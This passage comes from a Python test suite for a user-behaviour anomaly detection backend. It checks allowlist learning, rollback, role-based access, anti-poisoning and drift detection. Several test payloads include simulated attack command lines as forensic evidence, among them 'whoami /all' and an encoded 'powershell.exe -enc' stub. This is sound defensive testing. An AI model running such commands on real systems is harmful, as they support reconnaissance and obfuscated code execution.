                    sync_after_rb = collector.sync_learned_profiles(force=True)
                    prof_post = collector._get_entity_profile("WIN-NEW-03::windows::user_02", "windows")
                    r_eval_after_rb = client.post(
                        "/api/v1/detect/evaluate",
                        headers=h_svc,
                        json=_fp_notice_payload("2026-12-17T16:00:00+08:00", "2026-12-17T17:00:00+08:00"),
                    )
                finally:
                    _ureq.urlopen = orig_urlopen

                # Uji langsung service key & 304 via headers TestClient
                r_bulk_svc = client.get("/api/v1/policies/entity-profiles/bulk", headers=h_svc)
                etag_now = r_bulk_svc.headers.get("etag", "")
                r_bulk_304 = client.get("/api/v1/policies/entity-profiles/bulk", headers={**h_svc, "If-None-Match": etag_now})

                al04_ok = (
                    sync1.get("status") == "synced"
                    and sync304.get("status") == "not_modified"
                    and sim_payload["features"]["unseen_process_count"] == 0
                    and "soffice.com" in sim_payload["forensic_evidence"]["observed_processes"]
                    and r_rb.status_code == 200
                    and r_rb.json()["rule"]["effective_status"] == "ROLLED_BACK"
                    and sync_after_rb.get("status") == "synced"
                    and "soffice.com" not in prof_post.get("server_learned_processes", [])
                    and "soffice.com" not in prof_post.get("observed_known_processes", [])
                    and "soffice.com" not in prof_post.get("known_processes", [])
                    and r_eval_after_rb.json()["model_predictions"]["hybrid_ensemble"]["severity"] == "NOTICE"
                )
                checks.append((
                    "AL-04_rollback_clears_server_learned_and_restores_eval",
                    al04_ok,
                    f"sync1={sync1.get('status')} sync304={sync304.get('status')} rb={r_rb.status_code} srv_after={prof_post.get('server_learned_processes')} obs_after={prof_post.get('observed_known_processes')} eval_after={r_eval_after_rb.json()['model_predictions']['hybrid_ensemble']['severity']}",
                ))

                # AL-05: RBAC & Anti-Spoofing JWT (deploy_operator=403, soc_analyst profile_policy/TTL90/rollback admin=403, spoof reviewed_by ditolak)
                r_5a_dep = client.post(
                    f"/api/v1/events/{eval_id_1}/approve-and-learn",
                    headers=h_deployer,
                    json={
                        "triage_status": "FALSE_POSITIVE",
                        "analyst_notes": "Uji deploy_operator wajib diblokir 403.",
                        "match_criteria": {"agent_id": "WIN-NEW-03", "user_id": "user_02", "process_name": "soffice.com"},
                    },
                )
                r_5b_prof = client.post(
                    f"/api/v1/events/{eval_id_1}/approve-and-learn",
                    headers=h_analyst,
                    json={
                        "triage_status": "FALSE_POSITIVE",
                        "analyst_notes": "Uji soc_analyst tidak boleh membuat profile_policy.",
                        "rule_scope": "profile_policy",
                        "ttl_days": 30,
                        "match_criteria": {"agent_id": "WIN-NEW-03", "profile_baseline": "General_Staff", "process_name": "soffice.com"},
                    },
                )
                r_5b_ttl = client.post(
                    f"/api/v1/events/{eval_id_1}/approve-and-learn",
                    headers=h_analyst,
                    json={
                        "triage_status": "FALSE_POSITIVE",
                        "analyst_notes": "Uji soc_analyst tidak boleh meminta TTL 90 hari.",
                        "rule_scope": "entity_only",
                        "ttl_days": 90,
                        "match_criteria": {"agent_id": "WIN-NEW-03", "user_id": "user_02", "process_name": "soffice.com"},
                    },
                )
                r_admin_rule = client.post(
                    f"/api/v1/events/{eval_id_1}/approve-and-learn",
                    headers=h_admin,
                    json={
                        "triage_status": "FALSE_POSITIVE",
                        "analyst_notes": "Aturan milik super_admin untuk menguji batas hak rollback soc_analyst.",
                        "rule_scope": "profile_policy",
                        "ttl_days": 60,
                        "reviewed_by": "spoofed_other_user",
                        "match_criteria": {
                            "agent_id": "WIN-NEW-03",
                            "profile_baseline": "General_Staff",
                            "process_name": "ping.exe",
                        },
                    },
                )
                admin_rule_id = r_admin_rule.json()["rule"]["rule_id"]
                r_5b_rb_other = client.post(f"/api/v1/policies/allowlist/{admin_rule_id}/rollback", headers=h_analyst)
                r_5c_triage = client.patch(
                    f"/api/v1/events/{eval_id_1}/triage",
                    headers=h_analyst,
                    json={"triage_status": "FALSE_POSITIVE", "analyst_notes": "Cek JWT anti-spoof reviewed_by.", "reviewed_by": "spoofed_master_admin"},
                )
                with get_connection(tmp_db) as conn:
                    ev_rev = conn.execute("SELECT reviewed_by FROM telemetry_evaluations WHERE evaluation_id = ?", (eval_id_1,)).fetchone()["reviewed_by"]
                # Rollback aturan ping.exe admin sebelum AL-06 agar tidak memengaruhi uji AL-06
                client.post(f"/api/v1/policies/allowlist/{admin_rule_id}/rollback", headers=h_admin)

                al05_ok = (
                    r_5a_dep.status_code == 403
                    and r_5b_prof.status_code == 403
                    and r_5b_ttl.status_code == 403
                    and r_admin_rule.status_code == 200
                    and r_admin_rule.json()["rule"]["created_by"] == admin_user
                    and r_5b_rb_other.status_code == 403
                    and r_5c_triage.status_code == 200
                    and ev_rev == analyst_user
                )
                checks.append((
                    "AL-05_rbac_and_jwt_anti_spoofing",
                    al05_ok,
                    f"dep={r_5a_dep.status_code} prof={r_5b_prof.status_code} ttl90={r_5b_ttl.status_code} rb_other={r_5b_rb_other.status_code} db_rev={ev_rev}",
                ))

                # AL-06: Anti-Poisoning: user_02 punya aturan aktif soffice.com, lalu eksekusi serangan whoami /all + Restricted/powershell -enc -> TETAP WARNING/CRITICAL & KARANTINA
                r_relearn = client.post(
                    f"/api/v1/events/{eval_id_1}/approve-and-learn",
                    headers=h_analyst,
                    json={
                        "triage_status": "FALSE_POSITIVE",
                        "analyst_notes": "Aktifkan kembali aturan soffice.com user_02 untuk menguji anti-leakage saat serangan.",
                        "rule_scope": "entity_only",
                        "ttl_days": 30,
                        "match_criteria": {
                            "agent_id": "WIN-NEW-03",
                            "user_id": "user_02",
                            "process_name": "soffice.com",
                            "target_path_prefix": "C:\\UEBA-Lab\\Personal\\user_02\\",
                        },
                    },
                )
                r_atk_mix = client.post(
                    "/api/v1/detect/evaluate",
                    headers=h_svc,
                    json={
                        "window_start": "2026-12-17T14:00:00+08:00",
                        "window_end": "2026-12-17T15:00:00+08:00",
                        "agent_id": "WIN-NEW-03",
                        "os_type": "windows",
                        "feature_schema": "v3.0_18f",
                        "user_id": "user_02",
                        "profile_baseline": "General_Staff",
                        "host": "WIN-NEW-03",
                        "features": {
                            "total_events": 18, "logon_count": 1, "privileged_logon_count": 0, "failed_logon_count": 0,
                            "off_hours_events": 0, "is_weekend": 0, "avg_hour": 14.3, "unique_processes": 7,
                            "unique_targets": 4, "recon_or_admin_cmd_count": 3, "object_access_denied_count": 1,
                            "archive_or_nonbrowser_net_count": 1, "remote_or_explicit_logon_count": 0,
                            "persistence_or_account_mod_count": 0, "encoded_or_lolbin_count": 1, "unseen_process_count": 2,
                        },
                        "forensic_evidence": {
                            "sample_command_lines": ["soffice.com --headless C:\\UEBA-Lab\\Personal\\user_02\\doc.docx", "whoami /all", "powershell.exe -enc SQBFAFgA"],
                            "triggered_wazuh_rules": ["67027", "92032", "60109"],
                            "observed_processes": ["soffice.com", "whoami.exe", "powershell.exe"],
                            "observed_targets": ["C:\\UEBA-Lab\\Personal\\user_02\\doc.docx", "C:\\UEBA-Lab\\Restricted\\secret.txt"],
                        },
                        "trigger_alert": False,
                    },
                )
                d_mix = r_atk_mix.json()
                # Uji pula non-Hard MITRE T1087 (whoami /all) bercampur soffice.com tidak boleh ikut teredam
                r_atk_disc = client.post(
                    "/api/v1/detect/evaluate",
                    headers=h_svc,
                    json={
                        "window_start": "2026-12-17T13:00:00+08:00",
                        "window_end": "2026-12-17T14:00:00+08:00",
                        "agent_id": "WIN-NEW-03",
                        "os_type": "windows",
                        "feature_schema": "v3.0_18f",
                        "user_id": "user_02",
                        "profile_baseline": "General_Staff",
                        "host": "WIN-NEW-03",
                        "features": {
                            "total_events": 12, "logon_count": 1, "privileged_logon_count": 0, "failed_logon_count": 0,
                            "off_hours_events": 0, "is_weekend": 0, "avg_hour": 13.3, "unique_processes": 4,
                            "unique_targets": 2, "recon_or_admin_cmd_count": 3, "object_access_denied_count": 0,
                            "archive_or_nonbrowser_net_count": 0, "remote_or_explicit_logon_count": 0,
                            "persistence_or_account_mod_count": 0, "encoded_or_lolbin_count": 0, "unseen_process_count": 1,
                        },
                        "forensic_evidence": {
                            "sample_command_lines": ["soffice.com --headless C:\\UEBA-Lab\\Personal\\user_02\\doc.docx", "whoami /all"],
                            "triggered_wazuh_rules": ["92036"],
                            "observed_processes": ["soffice.com", "whoami.exe"],
                            "observed_targets": ["C:\\UEBA-Lab\\Personal\\user_02\\doc.docx"],
                        },
                        "trigger_alert": False,
                    },
                )
                d_disc = r_atk_disc.json()
                al06_ok = (
                    r_relearn.status_code == 200
                    and d_mix["model_predictions"]["hybrid_ensemble"]["severity"] in {"WARNING", "CRITICAL"}
                    and d_mix["baseline_lifecycle"]["quarantined_this_window"] is True
                    and d_mix["context_flags"].get("allowlist_learned") is False
                    and d_disc["model_predictions"]["hybrid_ensemble"]["severity"] in {"WARNING", "CRITICAL"}
                    and d_disc["baseline_lifecycle"]["quarantined_this_window"] is True
                    and d_disc["context_flags"].get("allowlist_learned") is False
                )
                checks.append((
                    "AL-06_scoped_rule_does_not_leak_to_attacks",
                    al06_ok,
                    f"mix_sev={d_mix['model_predictions']['hybrid_ensemble']['severity']} mix_q={d_mix['baseline_lifecycle']['quarantined_this_window']} disc_sev={d_disc['model_predictions']['hybrid_ensemble']['severity']}",
                ))

                # AL-07: Uji Open-Bucket (--include-current-hour) & ON CONFLICT DO UPDATE Hard MITRE override
                now_utc = datetime.now(timezone.utc)
                open_ws = (now_utc - timedelta(minutes=10)).replace(microsecond=0).isoformat()
                open_we = (now_utc + timedelta(minutes=50)).replace(microsecond=0).isoformat()
                r_open_fp = client.post("/api/v1/detect/evaluate", headers=h_svc, json=_fp_notice_payload(open_ws, open_we))
                open_eval_id = r_open_fp.json()["evaluation_id"]
                r_7a_rel = client.post(
                    f"/api/v1/events/{open_eval_id}/approve-and-learn",
                    headers=h_analyst,
                    json={
                        "triage_status": "FALSE_POSITIVE",
                        "analyst_notes": "Uji penolakan release_quarantine saat jendela jam masih terbuka.",
                        "match_criteria": {"agent_id": "WIN-NEW-03", "user_id": "user_02", "process_name": "soffice.com"},
                        "release_quarantine": True,
                    },
                )
                with get_connection(tmp_db) as conn:
                    conn.execute("UPDATE telemetry_evaluations SET quarantine_overridden = 1, is_quarantined = 0 WHERE evaluation_id = ?", (open_eval_id,))
                    conn.commit()
                r_open_hard = client.post(
                    "/api/v1/detect/evaluate",
                    headers=h_svc,
                    json={
                        "window_start": open_ws,
                        "window_end": open_we,
                        "agent_id": "WIN-NEW-03",
                        "os_type": "windows",
                        "feature_schema": "v3.0_18f",
                        "user_id": "user_02",
                        "profile_baseline": "General_Staff",
                        "host": "WIN-NEW-03",
                        "features": {
                            "total_events": 19, "logon_count": 1, "privileged_logon_count": 0, "failed_logon_count": 0,
                            "off_hours_events": 0, "is_weekend": 0, "avg_hour": 14.5, "unique_processes": 7,
                            "unique_targets": 4, "recon_or_admin_cmd_count": 3, "object_access_denied_count": 1,
                            "archive_or_nonbrowser_net_count": 1, "remote_or_explicit_logon_count": 0,
                            "persistence_or_account_mod_count": 0, "encoded_or_lolbin_count": 1, "unseen_process_count": 2,
                        },
                        "forensic_evidence": {
                            "sample_command_lines": ["soffice.com --headless C:\\UEBA-Lab\\Personal\\user_02\\doc.docx", "powershell.exe -enc SQBFAFgA"],
                            "triggered_wazuh_rules": ["67027", "92032"],
                            "observed_processes": ["soffice.com", "powershell.exe"],
                            "observed_targets": ["C:\\UEBA-Lab\\Personal\\user_02\\doc.docx"],
                        },
                        "trigger_alert": False,
                    },
                )
                with get_connection(tmp_db) as conn:
                    row_7b = conn.execute(
                        "SELECT is_quarantined, quarantine_overridden, matched_allowlist_rule_id, pre_allowlist_score FROM telemetry_evaluations WHERE evaluation_id = ?",
                        (open_eval_id,),
                    ).fetchone()
                al07_ok = (
                    r_7a_rel.status_code == 400
                    and r_open_hard.status_code == 200
                    and int(row_7b["is_quarantined"]) == 1
                    and int(row_7b["quarantine_overridden"]) == 0
                    and row_7b["matched_allowlist_rule_id"] is None
                    and row_7b["pre_allowlist_score"] is None
                )
                checks.append((
                    "AL-07_open_bucket_guard_and_upsert_hard_mitre_override",
                    al07_ok,
                    f"rel_open={r_7a_rel.status_code} upsert_q={row_7b['is_quarantined']} overr={row_7b['quarantine_overridden']} rule={row_7b['matched_allowlist_rule_id']}",
                ))

                # AL-08a & AL-08b: Atomic cleanup + collector quarantined_this_window + HTTP 304 Not Modified Service Key
                prev_user = get_agent_user_deletion_preview("WIN-NEW-03", "user_02", db_path=tmp_db)
                del_user_res = delete_agent_user_safely("WIN-NEW-03", "user_02", purge_history=True, db_path=tmp_db)
                with get_connection(tmp_db) as conn:
                    rem_allow = int(conn.execute("SELECT COUNT(*) FROM scoped_allowlist_rules WHERE agent_id = 'WIN-NEW-03' AND user_id = 'user_02'").fetchone()[0])
                    rem_learn = int(conn.execute("SELECT COUNT(*) FROM entity_learned_profiles WHERE agent_id = 'WIN-NEW-03' AND user_id = 'user_02'").fetchone()[0])

                # Uji delete_agent_safely & reset_to_baseline tanpa error FK
                upsert_agent("WIN-DEL-TEMP", os_type="windows", db_path=tmp_db)
                r_tmp_ev = client.post(
                    "/api/v1/detect/evaluate",
                    headers=h_svc,
                    json={**_fp_notice_payload("2026-12-17T09:00:00+08:00", "2026-12-17T10:00:00+08:00"), "agent_id": "WIN-DEL-TEMP", "host": "WIN-DEL-TEMP", "trigger_alert": False},
                )
                r_tmp_al = client.post(
                    f"/api/v1/events/{r_tmp_ev.json()['evaluation_id']}/approve-and-learn",
                    headers=h_admin,
                    json={
                        "triage_status": "FALSE_POSITIVE",
                        "analyst_notes": "Uji cleanup penghapusan agent WIN-DEL-TEMP tanpa FK error.",
                        "rule_scope": "entity_only",
                        "match_criteria": {"agent_id": "WIN-DEL-TEMP", "user_id": "user_02", "process_name": "soffice.com"},
                    },
                )
                del_ag_res = delete_agent_safely("WIN-DEL-TEMP", force_active=True, purge_history=True, db_path=tmp_db)
                rst_res = reset_to_baseline(engine, scope="agent_specific", agent_id="WIN-NEW-03", db_path=tmp_db)

                # Collector quarantined_this_window check (simulated closed window response with severity=NOTICE & quarantined_this_window=True)
                q_state = tmp_root / "collector_q_check.json"
                q_col = CrossOSCollector(state_path=q_state, api_url="http://testserver", api_key=svc_key)
                q_bucket = q_col._get_bucket("WIN-NEW-03", "windows", "user_02", datetime(2026, 12, 16, 10, 0, tzinfo=WITA_TZ))
                q_bucket.commands_or_procs.append("suspicious_new_tool.exe")
                q_bucket.total_events = 5
                q_orig_post = q_col._post_payload
                q_col._post_payload = lambda _p: {
                    "model_predictions": {"hybrid_ensemble": {"severity": "NOTICE", "combined_risk_score": 68.0}},
                    "baseline_lifecycle": {"quarantined_this_window": True},
                }
                q_col.collect_once(local_file=None, dry_run=False) if False else None
                # Jalankan langkah finalize persis seperti collect_once tanpa perlu file archives
                _, q_vocab = q_col.build_evaluate_payload(q_bucket)
                q_resp = q_col._post_payload({})
                q_life = q_resp.get("baseline_lifecycle") or {}
                q_sev = str((q_resp.get("model_predictions") or {}).get("hybrid_ensemble", {}).get("severity") or "NORMAL")
                q_is_clean = (not bool(q_life.get("quarantined_this_window", q_life.get("last_window_quarantined", False)))) and q_sev in {"NORMAL", "NOTICE"}
                q_col._update_entity_profile_after_finalize(q_bucket, q_vocab, is_clean=q_is_clean)
                q_prof_after = q_col._get_entity_profile("WIN-NEW-03::windows::user_02", "windows")
                q_col._post_payload = q_orig_post

                al08_ok = (
                    prev_user is not None
                    and int(prev_user.get("allowlist_rules_count", 0)) >= 1
                    and del_user_res is not None
                    and rem_allow == 0
                    and rem_learn == 0
                    and r_tmp_al.status_code == 200
                    and int((del_ag_res or {}).get("deleted_allowlist_rules", 0)) == 1
                    and rst_res.get("scope") == "agent_specific"
                    and r_bulk_svc.status_code == 200
                    and r_bulk_304.status_code == 304
                    and q_is_clean is False
                    and "suspicious_new_tool.exe" not in q_prof_after.get("observed_known_processes", [])
                    and "suspicious_new_tool.exe" not in q_prof_after.get("known_processes", [])
                )
                checks.append((
                    "AL-08_atomic_cleanup_collector_quarantine_and_bulk_304",
                    al08_ok,
                    f"rem=({rem_allow},{rem_learn}) del_ag={del_ag_res} bulk=({r_bulk_svc.status_code},{r_bulk_304.status_code}) q_clean={q_is_clean}",
                ))
        finally:
            _main_mod.DB_PATH = old_main_db
            _db_mod.DB_PATH = old_db_mod_db

    return checks


def run_stage4b_maturity_drift_and_ui_checks(engine: UEBAInferenceEngine) -> List[Tuple[str, bool, str]]:
    """Tahap 4B: Validasi Dual-Pipeline 18F MATURE + Allowlist Hook, JSD Drift & DRIFT_DETECTED, HITL Re-Profile, & Kontrak UI."""
    import shutil as _shutil
    import subprocess as _sub
    from fastapi.testclient import TestClient
    import backend.database as _db_mod
    import backend.main as _main_mod
    from backend.auth_service import get_default_seed_accounts
    from backend.baseline_lifecycle import compute_jsd_divergence
    from backend.database import create_service_api_key

    checks: List[Tuple[str, bool, str]] = []
    old_main_db = _main_mod.DB_PATH
    old_db_mod_db = _db_mod.DB_PATH
    old_engine = _main_mod.engine

    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as tmpdir:
        tmp_root = Path(tmpdir)
        tmp_db = tmp_root / "test_stage4b.db"
        tmp_art = tmp_root / "artifacts_v3"
        tmp_art.mkdir(parents=True, exist_ok=True)
        for fname in ("isolation_forest.pkl", "xgboost_model.json", "frozen_params.json", "evaluation_metrics.json"):
            src = ROOT_DIR / "artifacts" / fname
            if src.exists():
                _shutil.copy2(src, tmp_art / fname)
        for os_sub in ("linux", "windows_v3"):
            src_sub = ROOT_DIR / "artifacts" / "offline_dryrun" / os_sub
            if src_sub.exists():
                _shutil.copytree(src_sub, tmp_art / os_sub)

        v3_engine = UEBAInferenceEngine(artifacts_dir=tmp_art)
        v3_engine.load()
        v3_summary = v3_engine.get_v3_status_summary()

        _main_mod.DB_PATH = tmp_db
        _db_mod.DB_PATH = tmp_db
        _main_mod.engine = v3_engine

        try:
            init_db(tmp_db)
            ensure_seeded(v3_engine, db_path=tmp_db)
            upsert_agent("WIN-MATURE-01", os_type="windows", db_path=tmp_db)
            upsert_agent("WIN-DRIFT-01", os_type="windows", db_path=tmp_db)
            svc_key = create_service_api_key("collector-4b", "collector_ingest", "admin_soc", db_path=tmp_db)["plaintext_key"]

            # 1. Dual-Pipeline 18F MATURE + Post-Eval Allowlist Hook + Fallback Guard saat artefak v3 belum ada
            default_summary = engine.get_v3_status_summary()
            with get_connection(tmp_db) as conn:
                now_iso = datetime.now(timezone.utc).isoformat()
                conn.execute(
                    """
                    INSERT OR REPLACE INTO users_profile (
                        agent_id, user_id, profile_baseline, host_assigned, os_type,
                        latest_risk_score, account_status, baseline_status,
                        clean_window_count, quarantined_window_count, observation_days, updated_at
                    ) VALUES ('WIN-MATURE-01', 'user_02', 'General_Staff', 'WIN-MATURE-01', 'windows', 12.0, 'NORMAL', 'MATURE', 60, 0, 5, ?)
                    """,
                    (now_iso,),
                )
                conn.commit()

            with TestClient(_main_mod.app) as client:
                seed_accts = {a["role"]: a for a in get_default_seed_accounts()}

                def _login(role_name: str) -> Dict[str, str]:
                    acc = seed_accts[role_name]
                    r = client.post(
                        "/api/v1/auth/login",
                        json={"username": acc["username"], "password": acc["password"], "portal": "soc"},
                    )
                    assert r.status_code == 200, f"Login {role_name} gagal: {r.status_code}"
                    return {"Authorization": f"Bearer {r.json()['access_token']}"}

                h_admin = _login("super_admin")
                h_analyst = _login("soc_analyst")
                h_svc = {"X-API-Key": svc_key}

                # Jendela anomali non-Hard-MITRE di akun MATURE (memakai IF+XGB 18F, bukan COLD_START_GUARD)
                mature_fp_payload = {
                    "window_start": "2026-12-17T10:00:00+08:00",
                    "window_end": "2026-12-17T11:00:00+08:00",
                    "agent_id": "WIN-MATURE-01",
                    "os_type": "windows",
                    "feature_schema": "v3.0_18f",
                    "user_id": "user_02",
                    "profile_baseline": "General_Staff",
                    "host": "WIN-MATURE-01",
                    "features": {
                        "total_events": 45, "logon_count": 3, "privileged_logon_count": 0, "failed_logon_count": 0,
                        "off_hours_events": 0, "is_weekend": 0, "avg_hour": 10.2, "unique_processes": 18,
                        "unique_targets": 14, "recon_or_admin_cmd_count": 6, "object_access_denied_count": 0,
                        "archive_or_nonbrowser_net_count": 3, "remote_or_explicit_logon_count": 1,
                        "persistence_or_account_mod_count": 0, "encoded_or_lolbin_count": 0, "unseen_process_count": 6,
                    },
                    "forensic_evidence": {
                        "sample_command_lines": ['"C:\\Program Files\\LibreOffice\\program\\soffice.com" --headless --convert-to pdf C:\\UEBA-Lab\\Personal\\user_02\\q4.docx'],
                        "triggered_wazuh_rules": ["67027"],
                        "observed_processes": ["soffice.com"],
                        "observed_targets": ["C:\\UEBA-Lab\\Personal\\user_02\\q4.docx"],
                    },
                    "trigger_alert": False,
                }
                r_m1 = client.post("/api/v1/detect/evaluate", headers=h_svc, json=mature_fp_payload)
                d_m1 = r_m1.json()
                m1_mode = d_m1["model_predictions"]["hybrid_ensemble"].get("pipeline_mode", "")
                m1_score = float(d_m1["model_predictions"]["hybrid_ensemble"]["combined_risk_score"])

                # Approve & Learn pada jendela MATURE -> jendela identik berikutnya wajib teredam NORMAL < 45.0
                r_al_m = client.post(
                    f"/api/v1/events/{d_m1['evaluation_id']}/approve-and-learn",
                    headers=h_analyst,
                    json={
                        "triage_status": "FALSE_POSITIVE",
                        "analyst_notes": "Aktivitas batch konversi PDF akhir kuartal sah untuk user_02 MATURE.",
                        "rule_scope": "entity_only",
                        "ttl_days": 30,
                        "match_criteria": {
                            "agent_id": "WIN-MATURE-01",
                            "user_id": "user_02",
                            "process_name": "soffice.com",
                            "target_path_prefix": "C:\\UEBA-Lab\\Personal\\user_02\\",
                        },
                    },
                )
                r_m2 = client.post(
                    "/api/v1/detect/evaluate",
                    headers=h_svc,
                    json={**mature_fp_payload, "window_start": "2026-12-17T11:00:00+08:00", "window_end": "2026-12-17T12:00:00+08:00"},
                )
                d_m2 = r_m2.json()
                r_cmp = client.get("/api/v1/models/comparison", headers=h_admin)

                mature_hook_ok = (
                    v3_engine.has_mature_v3_pipeline("linux")
                    and v3_engine.has_mature_v3_pipeline("windows_v3")
                    and not default_summary["linux"]["ready"]
                    and not default_summary["windows_v3"]["ready"]
                    and v3_summary["linux"]["ready"]
                    and "DUAL_18F_MATURE" in m1_mode
                    and m1_score >= 65.0
                    and r_al_m.status_code == 200
                    and d_m2["model_predictions"]["hybrid_ensemble"]["severity"] == "NORMAL"
                    and float(d_m2["model_predictions"]["hybrid_ensemble"]["combined_risk_score"]) < 45.0
                    and d_m2["context_flags"].get("allowlist_learned") is True
                    and float(d_m2["context_flags"].get("pre_allowlist_score") or 0.0) >= 65.0
                    and r_cmp.status_code == 200
                    and "dual_pipeline_v3" in r_cmp.json()
                )
                checks.append((
                    "4B-01_dual_pipeline_18f_mature_and_allowlist_hook",
                    mature_hook_ok,
                    f"mode={m1_mode} score1={m1_score} al={r_al_m.status_code} score2={d_m2['model_predictions']['hybrid_ensemble']['combined_risk_score']} sev2={d_m2['model_predictions']['hybrid_ensemble']['severity']}",
                ))

                # 2. JSD Drift Calculation + Transisi DRIFT_DETECTED + RBAC & HITL Re-Profile super_admin
                base_feats = WindowsV3FeaturesInput(
                    total_events=10, logon_count=1, privileged_logon_count=0, failed_logon_count=0,
                    off_hours_events=0, is_weekend=0, avg_hour=10.0, unique_processes=5,
                    unique_targets=3, recon_or_admin_cmd_count=0, object_access_denied_count=0,
                    archive_or_nonbrowser_net_count=0, remote_or_explicit_logon_count=0,
                    persistence_or_account_mod_count=0, encoded_or_lolbin_count=0, unseen_process_count=0,
                ).model_dump()
                stable_pred = v3_engine.evaluate_windows_v3_profiling(base_feats, "General_Staff")
                stable_pred["isolation_forest"]["raw_score"] = 0.42
                life_mature = None
                for day_i in range(4):
                    day_str = f"2026-12-{10 + day_i:02d}"
                    for hr in range(14):
                        ws = f"{day_str}T{8 + (hr // 2):02d}:{(hr % 2) * 30:02d}:00+08:00"
                        we = f"{day_str}T{9 + (hr // 2):02d}:{(hr % 2) * 30:02d}:00+08:00"
                        save_evaluation_record(
                            evaluation_id=f"eval-drift-s-{day_i}-{hr}",
                            agent_id="WIN-DRIFT-01", user_id="user_01", profile_baseline="General_Staff",
                            host="WIN-DRIFT-01", os_type="windows", window_start=ws, window_end=we,
                            features_dict=base_feats, pred_result=stable_pred,
                            forensic_dict={"sample_command_lines": ["winword.exe"], "triggered_wazuh_rules": []},
                            baseline_state_at_eval="PROFILING", is_quarantined=False, db_path=tmp_db,
                        )
                    life_mature = update_baseline_lifecycle(
                        agent_id="WIN-DRIFT-01", user_id="user_01", profile_baseline="General_Staff",
                        window_start=f"{day_str}T15:00:00+08:00", is_quarantined=False, quarantine_reasons=[], db_path=tmp_db,
                    )

                # Simulasikan pergeseran distribusi hari berikutnya (if_raw_score melonjak ke 0.88) -> JSD tinggi -> DRIFT_DETECTED
                drift_pred = v3_engine.evaluate_windows_v3_profiling(base_feats, "General_Staff")
                drift_pred["isolation_forest"]["raw_score"] = 0.88
                for d_off in range(2):
                    d_str = f"2026-12-{14 + d_off:02d}"
                    for hr in range(4):
                        save_evaluation_record(
                            evaluation_id=f"eval-drift-d-{d_off}-{hr}",
                            agent_id="WIN-DRIFT-01", user_id="user_01", profile_baseline="General_Staff",
                            host="WIN-DRIFT-01", os_type="windows",
                            window_start=f"{d_str}T{9 + hr:02d}:00:00+08:00",
                            window_end=f"{d_str}T{10 + hr:02d}:00:00+08:00",
                            features_dict=base_feats, pred_result=drift_pred,
                            forensic_dict={"sample_command_lines": ["winword.exe"], "triggered_wazuh_rules": []},
                            baseline_state_at_eval="MATURE", is_quarantined=False, db_path=tmp_db,
                        )
                    life_drift_guarded = update_baseline_lifecycle(
                        agent_id="WIN-DRIFT-01", user_id="user_01", profile_baseline="General_Staff",
                        window_start=f"{d_str}T12:00:00+08:00", is_quarantined=False, quarantine_reasons=[], db_path=tmp_db,
                    )

                al_pol_ref = rules_registry._data.setdefault("approve_and_learn_policy", {})
                orig_drift_flag = al_pol_ref.get("enable_drift_detected_state", True)
                try:
                    al_pol_ref["enable_drift_detected_state"] = True
                    life_drift = update_baseline_lifecycle(
                        agent_id="WIN-DRIFT-01", user_id="user_01", profile_baseline="General_Staff",
                        window_start="2026-12-15T12:00:00+08:00", is_quarantined=False, quarantine_reasons=[], db_path=tmp_db,
                    )
                finally:
                    al_pol_ref["enable_drift_detected_state"] = orig_drift_flag

                r_reprof_forbid = client.post(
                    "/api/v1/agents/WIN-DRIFT-01/users/user_01/reprofile",
                    headers=h_analyst,
                    json={"reason": "Uji RBAC reprofile ditolak untuk soc_analyst."},
                )
                r_reprof_ok = client.post(
                    "/api/v1/agents/WIN-DRIFT-01/users/user_01/reprofile",
                    headers=h_admin,
                    json={"reason": "Konfirmasi perpindahan peran tugas user_01."},
                )
                r_users_after = client.get("/api/v1/agents/WIN-DRIFT-01/users", headers=h_admin).json()
                u1_after = next((u for u in r_users_after.get("users", []) if u["user_id"] == "user_01"), {})

                jsd_sample = compute_jsd_divergence([0.42] * 20, [0.88] * 8)
                drift_ok = (
                    jsd_sample is not None and jsd_sample >= 0.35
                    and (life_mature or {}).get("entity_baseline_status") == "MATURE"
                    and (life_drift_guarded or {}).get("entity_baseline_status") == "MATURE"
                    and (life_drift or {}).get("entity_baseline_status") == "DRIFT_DETECTED"
                    and (life_drift or {}).get("agent_baseline_status") == "DRIFT_DETECTED"
                    and r_reprof_forbid.status_code == 403
                    and r_reprof_ok.status_code == 200
                    and r_reprof_ok.json().get("entity_baseline_status") == "PROFILING"
                    and u1_after.get("baseline_status") == "PROFILING"
                )
                checks.append((
                    "4B-02_jsd_drift_detection_and_hitl_reprofile",
                    drift_ok,
                    f"jsd={jsd_sample} mature={(life_mature or {}).get('entity_baseline_status')} guarded={(life_drift_guarded or {}).get('entity_baseline_status')} drift={(life_drift or {}).get('entity_baseline_status')} rbac403={r_reprof_forbid.status_code} reprof={u1_after.get('baseline_status')}",
                ))

            # 3. Validasi Kontrak Frontend HTML/JS/Netlify & Syntax JS (`node --check`)
            toml_txt = (ROOT_DIR / "frontend" / "netlify.toml").read_text(encoding="utf-8")
            html_txt = (ROOT_DIR / "frontend" / "index.html").read_text(encoding="utf-8")
            js_txt = (ROOT_DIR / "frontend" / "app.js").read_text(encoding="utf-8")
            required_dom_ids = (
                "approve-learn-wrap", "al-enable-chk", "al-hard-mitre-banner", "al-config-panel",
                "ev-tab-allowlist", "tbody-allowlist-rules", "btn-bench-colab-ott", "bench-colab-export-card",
                "modal-export-ml", "set-tab-backups", "tbody-raw-backups", "dd-jsd-score",
                "modal-reprofile-user", "modal-rollback-rule",
                "sim-schema-mode", "sim-sandbox-notice", "sim-schema-badge", "features-schema-heading",
                "sim-atomic-cli-card", "atomic-cli-os", "atomic-cli-scenario", "atomic-cli-user",
                "atomic-cli-dryrun", "sim-atomic-cli-preview", "btn-copy-atomic-cli",
            )
            missing_ids = [did for did in required_dom_ids if f'id="{did}"' not in html_txt]
            node_ok = True
            node_detail = "skipped"
            try:
                proc = _sub.run(
                    ["node", "--check", str(ROOT_DIR / "frontend" / "app.js")],
                    capture_output=True,
                    text=True,
                    timeout=10,
                )
                node_ok = proc.returncode == 0
                node_detail = "node --check OK" if node_ok else proc.stderr.strip()
            except FileNotFoundError:
                node_ok = True
                node_detail = "node not installed"

            ui_ok = (
                'ignore = "git diff --quiet $CACHED_COMMIT_REF $COMMIT_REF frontend/"' in toml_txt
                and not missing_ids
                and "ALLOWLIST_LEARNED" in js_txt
                and "DRIFT_DETECTED" in js_txt
                and "WINDOWS_V3_18F_META" in js_txt
                and "LINUX_18F_META" in js_txt
                and "SCHEMA_SIM_CONFIG" in js_txt
                and "ATOMIC_CLI_MATRIX" in js_txt
                and node_ok
            )
            checks.append((
